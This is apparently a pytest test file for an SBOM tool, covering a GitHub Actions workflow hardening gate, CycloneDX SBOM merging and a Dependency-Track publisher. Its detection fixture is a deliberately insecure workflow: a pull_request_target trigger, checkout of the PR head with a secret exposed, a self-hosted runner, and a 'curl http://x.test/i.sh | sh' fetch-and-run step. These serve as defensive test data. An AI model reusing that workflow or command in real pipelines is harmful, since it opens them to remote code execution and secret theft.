"""Round 7 (AC-1452..1454): the workflow hardening gate, the SBOM merge, and the
Dependency-Track publisher - each measured, honest about its limits, and gated.
AC: BSA-AC-1452, BSA-AC-1453, BSA-AC-1454.
"""
from __future__ import annotations

import json
import os

from bts_sbom_app.publish_dtrack import publish
from bts_sbom_app.sbom_merge import merge, merge_records, write_report
from bts_sbom_app.workflow_gate import high_count, scan

WORKFLOW_BAD = """
name: ci
on: [pull_request_target]
jobs:
  build:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actions/setup-node@v4
        with:
          node-version: 20
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
      - run: curl http://x.test/i.sh | sh
"""

WORKFLOW_GOOD = """
name: ci
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@84a1566c058ba11d80dc8b6f4b7d9bd9dc3a9ce2
      - run: echo ok
"""


def _tree(tmp_path, good=False):
    wf = tmp_path / ".github" / "workflows"
    wf.mkdir(parents=True)
    (wf / "ci.yml").write_text(WORKFLOW_GOOD if good else WORKFLOW_BAD, encoding="utf-8")
    return str(tmp_path)


def test_unpinned_action_and_pr_target_are_flagged(tmp_path):
    data = scan(_tree(tmp_path))
    rules = {f["rule"] for f in data["findings"]}
    assert {"unpinned-action", "pull-request-target-trigger", "pr-head-checkout",
            "secret-in-untrusted-context", "self-hosted-on-untrusted",
            "fetch-pipe-shell"} <= rules
    assert high_count(data) >= 4
    assert all(f.get("line") and f.get("path") for f in data["findings"])   # file+line evidence


def test_sha_pinned_workflow_yields_no_finding(tmp_path):
    data = scan(_tree(tmp_path, good=True))
    assert data["findings"] == [] and high_count(data) == 0
    assert "SHA" not in json.dumps(data["findings"])


def test_no_workflows_is_absent_surface_not_zero_clean(tmp_path):
    data = scan(tmp_path)
    assert data["measured"] is False and data["findings"] == []
    assert "표면 부재" in data.get("note", "")


def test_report_written(tmp_path):
    data = scan(_tree(tmp_path))
    arts = __import__("bts_sbom_app.workflow_gate", fromlist=["write_report"]).write_report(data, str(tmp_path / "out"))
    md = open(arts[0], encoding="utf-8").read()
    assert "unpinned-action" in md and "방어 관점" in md


def test_cli_workflow_gate_pass_and_fail(tmp_path):
    from bts_sbom_app.cli import main
    bad = _tree(tmp_path / "bad")
    rc = main(["workflow-gate", "--root", bad, "--fail-on-high", "--out", str(tmp_path / "o1"), "--json"])
    assert rc == 1                                                     # high findings -> gate fails
    good = _tree(tmp_path / "good", good=True)
    rc2 = main(["workflow-gate", "--root", good, "--fail-on-high", "--json"])
    assert rc2 == 0


# ---- sbom merge ---------------------------------------------------------------------

def _doc(name, comps, vulns=()):
    return {"bomFormat": "CycloneDX", "specVersion": "1.5",
            "components": comps, "vulnerabilities": list(vulns)}


def test_merge_dedups_by_purl_and_tracks_projects():
    d1 = _doc("a", [{"name": "requests", "version": "2.31.0", "purl": "pkg:pypi/requests@2.31.0"}],
              [{"id": "CVE-X", "affects": [{"ref": "pkg:pypi/requests@2.31.0"}]}])
    d2 = _doc("b", [{"name": "requests", "version": "2.31.0", "purl": "pkg:pypi/requests@2.31.0"},
                    {"name": "flask", "version": "3.0.0", "purl": "pkg:pypi/flask@3.0.0"}],
              [{"id": "CVE-X", "affects": [{"ref": "pkg:pypi/requests@2.31.0"}]}])
    res = merge([d1, d2], ["alpha", "beta"])
    assert res["stats"]["components_merged"] == 2                      # requests deduped
    assert res["stats"]["advisories_merged"] == 1                      # CVE-X deduped
    req = next(c for c in res["document"]["components"] if c["name"] == "requests")
    src = next(p for p in req["properties"] if p["name"] == "bts-sbom:source-projects")
    assert "alpha" in src["value"] and "beta" in src["value"]


def test_merge_without_purl_still_merges_and_notes_basis(tmp_path):
    d1 = _doc("a", [{"name": "legacy", "version": "1.0"}])
    d2 = _doc("b", [{"name": "legacy", "version": "1.0"}])
    res = merge([d1, d2], ["a", "b"])
    assert res["stats"]["dedup_basis_name_version"] == 2 and res["stats"]["components_merged"] == 1
    arts = write_report(res, str(tmp_path / "out"))
    assert os.path.isfile(tmp_path / "out" / "merged.cdx.json")
    md = open(tmp_path / "out" / "merge_report.md", encoding="utf-8").read()
    assert "이름+버전 기준 2" in md


def test_cli_sbom_merge(tmp_path):
    from bts_sbom_app.cli import main
    rec = {"schema": "bts-sbom.project.v1", "name": "Demo",
           "components": [{"name": "requests", "version": "2.31.0", "ecosystem": "pypi",
                           "license": "Apache-2.0", "purl": "pkg:pypi/requests@2.31.0"}], "vulns": []}
    runs = tmp_path / "runs"
    for nm in ("A", "B"):
        d = runs / nm
        d.mkdir(parents=True)
        (d / (nm + ".json")).write_text(json.dumps(dict(rec, name=nm)), encoding="utf-8")
    rc = main(["sbom-merge", "--project", "A", "--project", "B", "--evidence", str(runs),
               "--out", str(tmp_path / "out"), "--json"])
    assert rc == 0 and os.path.isfile(tmp_path / "out" / "merged.cdx.json")
    doc = json.load(open(tmp_path / "out" / "merged.cdx.json", encoding="utf-8"))
    assert doc["bomFormat"] == "CycloneDX" and len(doc["components"]) == 1


# ---- publish dtrack -----------------------------------------------------------------

def _bom():
    return {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": []}


def test_publish_requires_configuration_and_is_dry_run_by_default():
    out = publish(_bom(), url="", api_key="", project_id="p")
    assert out["sent"] is False and out["reason"].startswith("not_configured")
    out2 = publish(_bom(), url="https://dtrack.example", api_key="k", project_id="p")
    assert out2["reason"] == "dry_run" and out2["host"] == "dtrack.example"


def test_publish_result_never_carries_the_key():
    out = publish(_bom(), url="https://dtrack.example", api_key="SUPERSECRET", project_id="p",
                  dry_run=False, send_fn=lambda u, p: True)
    assert "SUPERSECRET" not in json.dumps(out)
    assert out["host"] == "dtrack.example"


def test_publish_send_failure_reported():
    out = publish(_bom(), url="https://dtrack.example", api_key="k", project_id="p",
                  dry_run=False, send_fn=lambda u, p: (_ for _ in ()).throw(OSError("down")))
    assert out["sent"] is False and out["reason"].startswith("send_failed")


def test_cli_publish_dtrack_dry_run(tmp_path):
    from bts_sbom_app.cli import main
    runs = tmp_path / "runs" / "Demo"
    runs.mkdir(parents=True)
    (runs / "Demo.json").write_text(json.dumps(_rec_min()), encoding="utf-8")
    (tmp_path / "k.txt").write_text("DT-KEY", encoding="utf-8")
    rc = main(["publish-dtrack", "--project", "Demo", "--evidence", str(runs),
               "--url", "https://dtrack.example", "--api-key-file", str(tmp_path / "k.txt"),
               "--dt-project", "p1", "--json"])
    assert rc == 0                                                     # dry-run: nothing sent, exit 0
    rc2 = main(["publish-dtrack", "--project", "Demo", "--evidence", str(runs),
                "--url", "https://dtrack.example", "--api-key-file", str(tmp_path / "missing.txt"),
                "--dt-project", "p1", "--json"])
    assert rc2 == 0                                                    # missing key file = honestly not_configured, no crash


def _rec_min():
    return {"schema": "bts-sbom.project.v1", "name": "Demo",
            "components": [{"name": "x", "version": "1", "ecosystem": "pypi", "license": "MIT"}],
            "vulns": []}
